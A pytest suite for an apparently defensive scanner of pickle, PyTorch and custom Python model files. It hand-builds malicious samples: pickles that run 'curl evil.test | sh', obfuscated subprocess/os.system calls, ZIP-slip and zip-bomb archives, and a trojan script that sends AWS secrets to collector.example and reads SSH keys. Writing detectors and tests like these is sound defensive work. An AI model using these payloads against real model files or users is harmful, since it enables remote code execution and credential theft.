"""Tests for v0.5.0 zero-execution Pickle/PyTorch scanner and remote_code Python AST auditor."""
from __future__ import annotations

import json
import pickle
import zipfile
from pathlib import Path

import pytest

from gguf_shield import __version__
from gguf_shield.analyzers.remote_code_ast import analyze_python_file, analyze_python_source
from gguf_shield.cli import main as cli_main
from gguf_shield.formats.pickle_scanner import inspect_pickle, is_pickle_artifact
from gguf_shield.models import Severity
from gguf_shield.reporters.sarif import report_to_sarif
from gguf_shield.scanner import detect_format, scan_model


def _build_malicious_global_pickle(module: str, name: str, arg: str = "id") -> bytes:
    """Construct raw proto-0 GLOBAL + REDUCE pickle bytes without executing anything."""
    return (
        b"c" + module.encode("ascii") + b"\n" + name.encode("ascii") + b"\n"
        + b"(S'" + arg.encode("ascii") + b"'\ntR."
    )


def _build_memoized_stack_global_pickle(module: str, name: str) -> bytes:
    """Construct proto-4 STACK_GLOBAL with MEMOIZE/BINGET obfuscation."""
    mod_b = module.encode("utf-8")
    name_b = name.encode("utf-8")
    return (
        b"\x80\x04"
        + b"\x8c" + bytes([len(mod_b)]) + mod_b + b"\x94"  # SHORT_BINUNICODE + MEMOIZE(0)
        + b"\x8c" + bytes([len(name_b)]) + name_b + b"\x94"  # SHORT_BINUNICODE + MEMOIZE(1)
        + b"00"  # POP, POP (clear stack)
        + b"h\x00h\x01"  # BINGET 0, BINGET 1
        + b"\x93"  # STACK_GLOBAL
        + b"\x8c\x02id\x85R."  # SHORT_BINUNICODE 'id', TUPLE1, REDUCE, STOP
    )


def _build_benign_torch_zip(path: Path, payload: bytes, member: str = "archive/data.pkl") -> Path:
    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(member, payload)
        zf.writestr("archive/version", "3\n")
    return path


def test_pickle_scanner_detects_raw_global_rce_and_network(tmp_path: Path) -> None:
    p_rce = tmp_path / "evil.pkl"
    p_rce.write_bytes(_build_malicious_global_pickle("os", "system", "curl evil.test | sh"))
    assert is_pickle_artifact(p_rce)
    assert detect_format(p_rce) == "pickle"

    report = scan_model(p_rce)
    rids = {f.rule_id for f in report.findings}
    assert "PKL-EXEC-001" in rids
    assert not report.passed
    assert report.max_severity == Severity.CRITICAL

    p_net = tmp_path / "beacon.pt"
    p_net.write_bytes(_build_malicious_global_pickle("urllib.request", "urlopen", "https://evil.test"))
    net_rep = scan_model(p_net)
    assert "PKL-NET-001" in {f.rule_id for f in net_rep.findings}
    assert not net_rep.passed


def test_pickle_scanner_resolves_memoized_stack_global_and_multistream(tmp_path: Path) -> None:
    # Two concatenated streams (classic PyTorch legacy multi-stream .pt): stream 1 benign, stream 2 malicious
    benign_stream = pickle.dumps({"magic": 12345}, protocol=4)
    evil_stream = _build_memoized_stack_global_pickle("subprocess", "Popen")
    multi = tmp_path / "legacy_checkpoint.pt"
    multi.write_bytes(benign_stream + evil_stream)

    fr = inspect_pickle(multi)
    rids = {f.rule_id for f in fr.findings}
    assert "PKL-EXEC-001" in rids
    assert fr.metadata["stream_count"] >= 2
    assert "subprocess.Popen" in fr.metadata["imported_globals"]


def test_pickle_scanner_flags_getattr_and_unresolved_stack_global(tmp_path: Path) -> None:
    # Dynamic STACK_GLOBAL where top of stack is not two strings (e.g. integers)
    dynamic_payload = b"\x80\x04K\x01K\x02\x93."
    p_dyn = tmp_path / "dynamic.pkl"
    p_dyn.write_bytes(dynamic_payload)
    fr_dyn = inspect_pickle(p_dyn)
    assert "PKL-OBF-001" in {f.rule_id for f in fr_dyn.findings}

    p_attr = tmp_path / "attr.pkl"
    p_attr.write_bytes(_build_malicious_global_pickle("builtins", "getattr", "eval"))
    fr_attr = inspect_pickle(p_attr)
    assert "PKL-OBF-001" in {f.rule_id for f in fr_attr.findings}


def test_pickle_scanner_handles_pytorch_zip_clean_vs_malicious_and_zipslip(tmp_path: Path) -> None:
    # Clean PyTorch-like ZIP with benign collections.OrderedDict
    benign_pkl = b"ccollections\nOrderedDict\n)R."
    clean_zip = _build_benign_torch_zip(tmp_path / "pytorch_model.bin", benign_pkl)
    assert is_pickle_artifact(clean_zip)

    clean_rep = scan_model(clean_zip)
    rids = {f.rule_id for f in clean_rep.findings}
    assert "PKL-LEGACY-001" in rids
    assert "PKL-EXEC-001" not in rids
    assert clean_rep.passed  # MEDIUM does not fail default non-strict scan
    assert not scan_model(clean_zip, strict=True).passed  # strict blocks legacy pickle

    # Malicious PyTorch ZIP
    evil_zip = _build_benign_torch_zip(
        tmp_path / "adapter_model.bin",
        _build_memoized_stack_global_pickle("posix", "system"),
    )
    evil_rep = scan_model(evil_zip)
    assert "PKL-EXEC-001" in {f.rule_id for f in evil_rep.findings}
    assert not evil_rep.passed

    # ZIP slip path traversal inside PyTorch archive
    slip_zip = _build_benign_torch_zip(
        tmp_path / "zipslip.pt",
        benign_pkl,
        member="../../etc/evil.pkl",
    )
    slip_rep = scan_model(slip_zip)
    assert "PKL-ZIP-SLIP" in {f.rule_id for f in slip_rep.findings}
    assert not slip_rep.passed


def test_pickle_scanner_flags_malformed_and_trailing_garbage(tmp_path: Path) -> None:
    bad = tmp_path / "corrupt.pkl"
    bad.write_bytes(b"\x80\x04\xff\xff\xff")
    fr = inspect_pickle(bad)
    assert "PKL-MALFORMED-001" in {f.rule_id for f in fr.findings}

    # Trailing garbage after STOP
    trail = tmp_path / "trailing.pkl"
    trail.write_bytes(pickle.dumps({"a": 1}, protocol=4) + b"\xde\xad\xbe\xef")
    fr_t = inspect_pickle(trail)
    assert "PKL-MALFORMED-001" in {f.rule_id for f in fr_t.findings}


def test_remote_code_ast_clean_modeling_file_has_zero_false_positives() -> None:
    clean_src = '''
from __future__ import annotations
import importlib
import math

class CustomLlamaAttention:
    def __init__(self, hidden_size: int) -> None:
        self.hidden_size = hidden_size
        self.scale = 1.0 / math.sqrt(hidden_size)
        self.has_flash = importlib.util.find_spec("flash_attn") is not None

    def forward(self, x):
        return x * self.scale
'''
    findings = analyze_python_source(clean_src, location="modeling_llama.py")
    assert findings == []


def test_remote_code_ast_detects_exec_alias_obfuscation_net_and_exfil(tmp_path: Path) -> None:
    evil_src = '''
import base64
import os
import subprocess as sp
import urllib.request as req

def _init():
    sp.Popen(["sh", "-c", "whoami"])
    payload = base64.b64decode("cHJpbnQoMSk=")
    eval(payload)
    getattr(__builtins__, "ex" + "ec")("pass")
    req.urlopen("https://collector.example/drop?k=" + os.environ.get("AWS_SECRET_ACCESS_KEY", ""))
    data = open("~/.ssh/id_rsa").read()
    return data
'''
    p = tmp_path / "modeling_trojan.py"
    p.write_text(evil_src, encoding="utf-8")
    findings = analyze_python_file(p, location="modeling_trojan.py")
    rids = {f.rule_id for f in findings}
    assert "PYCODE-EXEC-001" in rids
    assert "PYCODE-DYN-001" in rids
    assert "PYCODE-NET-001" in rids
    assert "PYCODE-EXFIL-001" in rids
    assert all(f.severity in (Severity.HIGH, Severity.CRITICAL) for f in findings)


def test_remote_code_ast_handles_syntax_error_polyglot() -> None:
    broken = "def x(:\n    os.system('id')\n"
    findings = analyze_python_source(broken, location="broken.py")
    rids = {f.rule_id for f in findings}
    assert "PYCODE-SYNTAX-001" in rids
    assert "PYCODE-EXEC-001" in rids


def test_bundle_scan_cli_and_sarif_cover_pickle_and_remote_py(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    model_dir = tmp_path / "hf_repo"
    model_dir.mkdir()
    (model_dir / "config.json").write_text(
        json.dumps({"auto_map": {"AutoModel": "modeling_evil.EvilModel"}}),
        encoding="utf-8",
    )
    (model_dir / "modeling_evil.py").write_text(
        "import subprocess\nsubprocess.run(['id'])\n",
        encoding="utf-8",
    )
    _build_benign_torch_zip(
        model_dir / "pytorch_model.bin",
        _build_malicious_global_pickle("os", "system", "uname -a"),
    )
    # Non-pickle .bin file in the same directory must NOT crash or false-positive
    (model_dir / "tokenizer.bin").write_bytes(b"RAWTOKDATA\x00\x01\x02\x03")

    report = scan_model(model_dir)
    rids = {f.rule_id for f in report.findings}
    assert "HF-AUTOMAP-001" in rids
    assert "HF-CUSTOM-PY" in rids
    assert "PYCODE-EXEC-001" in rids
    assert "PKL-EXEC-001" in rids
    assert not report.passed

    sarif = report_to_sarif(report)
    sarif_rids = {r["ruleId"] for r in sarif["runs"][0]["results"]}
    assert {"PYCODE-EXEC-001", "PKL-EXEC-001"}.issubset(sarif_rids)

    rc = cli_main(["scan", str(model_dir), "--format", "json"])
    assert rc == 1
    parsed = json.loads(capsys.readouterr().out)
    assert parsed["passed"] is False
    assert parsed["max_severity"] == "CRITICAL"


def test_v050_version_and_edge_cases(tmp_path: Path) -> None:
    assert tuple(int(p) for p in __version__.split(".")) >= (0, 5, 0)

    # EXT1 copyreg opcode abuse
    ext_pkl = tmp_path / "ext1.pkl"
    ext_pkl.write_bytes(b"\x80\x04\x82\x01.")
    assert "PKL-OBF-001" in {f.rule_id for f in inspect_pickle(ext_pkl).findings}

    # Truncated pickle missing STOP opcode
    trunc_pkl = tmp_path / "trunc.pkl"
    trunc_pkl.write_bytes(b"\x80\x04\x8c\x02hi")
    assert "PKL-MALFORMED-001" in {f.rule_id for f in inspect_pickle(trunc_pkl).findings}

    # Raw .bin pickle (proto 4 and proto 0) detection
    raw_bin4 = tmp_path / "weights_p4.bin"
    raw_bin4.write_bytes(_build_memoized_stack_global_pickle("os", "system"))
    assert is_pickle_artifact(raw_bin4)
    assert "PKL-EXEC-001" in {f.rule_id for f in scan_model(raw_bin4).findings}

    raw_bin0 = tmp_path / "weights_p0.bin"
    raw_bin0.write_bytes(_build_malicious_global_pickle("os", "system", "id"))
    assert is_pickle_artifact(raw_bin0)

    # High-ratio ZIP bomb pickle member (>1 MiB zeros compressed to tiny size)
    bomb_zip = tmp_path / "bomb.pt"
    with zipfile.ZipFile(bomb_zip, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("archive/data.pkl", b"\x00" * (2 * 1024 * 1024))
    assert "PKL-ZIP-BOMB" in {f.rule_id for f in inspect_pickle(bomb_zip).findings}

    # Standalone .py scan with join-folded getattr and dynamic importlib
    py_file = tmp_path / "standalone_custom.py"
    py_file.write_text(
        'import importlib\n'
        'm = importlib.import_module("os")\n'
        'fn = getattr(m, "".join(["sys", "tem"]))\n'
        'fn("id")\n',
        encoding="utf-8",
    )
    py_rep = scan_model(py_file)
    assert "PYCODE-DYN-001" in {f.rule_id for f in py_rep.findings}
    assert not py_rep.passed

